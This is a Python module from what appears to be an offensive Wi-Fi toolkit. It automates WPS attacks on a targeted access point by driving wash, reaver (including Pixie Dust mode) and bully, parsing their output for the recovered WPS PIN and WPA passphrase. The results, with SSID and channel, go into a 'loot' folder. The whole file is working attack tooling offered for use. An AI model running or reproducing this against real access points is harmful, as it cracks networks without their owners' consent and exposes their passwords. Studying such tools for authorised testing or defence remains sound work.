"""WPS survey and PixieDust/PIN attack helpers."""

from __future__ import annotations

import datetime as dt
import re
import time
from dataclasses import dataclass
from pathlib import Path

from . import attacklab, scalpel
from .capability import tool

BSSID_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")


@dataclass
class WpsResult:
    pin: str = ""
    psk: str = ""
    locked: bool = False
    rate_limited: bool = False
    output: str = ""
    elapsed: float = 0.0


def loot_dir(paths) -> Path:
    return attacklab.loot_root(paths) / "wps"


def available() -> dict[str, bool]:
    return {
        "wash": tool("wash") is not None,
        "reaver": tool("reaver") is not None,
        "bully": tool("bully") is not None,
    }


def build_wash_argv(mon: str) -> list[str]:
    return ["wash", "-i", mon, "-s", "-2", "-j"]


def build_reaver_argv(mon: str, bssid: str, channel: str, mode: str = "pin") -> list[str]:
    argv = ["reaver", "-i", mon, "-b", bssid, "-c", str(channel), "-vv"]
    if mode == "pixie":
        argv += ["-K", "1"]
    return argv


def build_bully_argv(mon: str, bssid: str, channel: str) -> list[str]:
    return ["bully", "-b", bssid, "-c", str(channel), "-d", "-v", "3", "-i", mon]


def parse_result(lines: list[str]) -> WpsResult:
    result = WpsResult(output="\n".join(lines[-100:]))
    for line in lines:
        low = line.lower()
        if "rate limiting" in low or "rate-limit" in low or "detected ap rate limit" in low:
            result.rate_limited = True
        if "wps locked" in low or "ap locked" in low or "locked" in low and "wps" in low:
            result.locked = True
        match = re.search(r"(?:WPS PIN|Pin)\s*[:=]\s*'?([0-9]{4,8})'?", line, re.I)
        if match:
            result.pin = match.group(1)
        match = re.search(r"(?:WPA PSK|WPS PSK|PSK)\s*[:=]\s*'?([^'\r\n]+)'?", line, re.I)
        if match and "wps" not in match.group(1).lower():
            result.psk = match.group(1).strip()
    return result


def _run(argv: list[str], job, timeout: float) -> tuple[int, list[str]]:
    from ..jobs import stream_command
    lines: list[str] = []
    rc = stream_command(job, argv, timeout=max(20.0, timeout), collect=lines)
    return rc, lines


def scan(mon: str, job, timeout: float = 25) -> bool:
    if tool("wash") is None:
        job.log("!wash is not installed")
        return False
    argv = build_wash_argv(mon)
    rc, _ = _run(argv, job, timeout)
    return rc == 0


def attack(mon: str, target: scalpel.Target, mode: str, timeout: float,
           job, paths) -> WpsResult:
    if not BSSID_RE.match(target.bssid or ""):
        job.log(f"!invalid BSSID {target.bssid!r}")
        return WpsResult()
    started = time.monotonic()
    result = WpsResult()
    reaver = tool("reaver") is not None
    bully = tool("bully") is not None
    if not reaver and not bully:
        job.log("!reaver and bully are missing")
        return result

    attempts: list[str]
    if mode == "auto":
        attempts = ["pixie", "pin"]
    else:
        attempts = [mode if mode in ("pixie", "pin") else "pin"]

    remaining = max(20.0, timeout)
    lines: list[str] = []
    for attempt in attempts:
        if remaining <= 5:
            break
        chunk = remaining if len(attempts) == 1 else min(remaining, max(60.0, timeout / 2))
        if reaver:
            argv = build_reaver_argv(mon, target.bssid, target.channel, attempt)
        elif bully:
            argv = build_bully_argv(mon, target.bssid, target.channel)
        else:
            break
        job.log(f"# WPS {attempt} attempt on {target.bssid}")
        rc, part = _run(argv, job, chunk)
        lines += part
        result = parse_result(lines)
        remaining -= chunk
        if result.psk or result.pin or result.locked or result.rate_limited:
            break
        if rc == 127:
            break

    result.elapsed = time.monotonic() - started
    result.output = "\n".join(lines[-120:])
    if result.psk or result.pin:
        root = loot_dir(paths) / dt.datetime.now().strftime("wps-%Y%m%d-%H%M%S")
        root.mkdir(parents=True, exist_ok=True, mode=0o700)
        try:
            (root / "result.txt").write_text(
                f"bssid={target.bssid}\nssid={target.ssid}\n"
                f"channel={target.channel}\nmode={mode}\n"
                f"pin={result.pin}\npsk={result.psk}\n"
                f"locked={result.locked}\nrate_limited={result.rate_limited}\n",
                encoding="utf-8",
            )
            job.log(f"+ WPS result saved to {root}")
        except OSError as exc:
            job.log(f"!could not save WPS result: {exc}")
    elif result.locked or result.rate_limited:
        job.log("!the AP locked or rate-limited WPS")
    else:
        job.log("!no WPS PIN/PSK recovered")
    return result
